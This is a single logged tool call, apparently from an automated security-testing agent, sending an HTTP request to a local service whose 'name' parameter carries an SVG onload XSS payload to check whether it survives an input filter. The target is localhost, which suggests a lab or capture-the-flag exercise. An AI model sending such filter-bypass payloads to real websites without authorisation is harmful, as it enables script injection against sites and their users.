# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if svg/onload survives filter","directly_call_identifier":"test_svg_onload_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"svg","query-params":"name=\"\u003e\u003csvg/onload=alert('XSS')\u003e","timeout":10,"url":"http://127.0.0.1:32823/page"}}
```

